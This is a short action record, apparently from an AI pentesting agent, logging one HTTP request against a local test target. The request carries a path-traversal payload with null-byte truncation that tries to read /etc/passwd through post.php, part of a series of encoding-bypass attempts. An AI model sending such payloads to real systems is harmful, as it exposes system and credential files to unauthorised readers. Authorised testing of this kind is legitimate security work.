# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含root:或Directory traversal detected","directly_call_identifier":"post_php_null_byte_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"root:","method":"GET","query-params":"id=../../../../../../etc/passwd%00","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/post.php"},"next_movements":[{"content":"执行 /post.php?id= 6种编码绕过载荷测试（已完成URL编码/双重编码/UTF-8超集，继续空字节截断与大小写混合）","id":"lfi_post_php_bypass","op":"doing"}]}
```

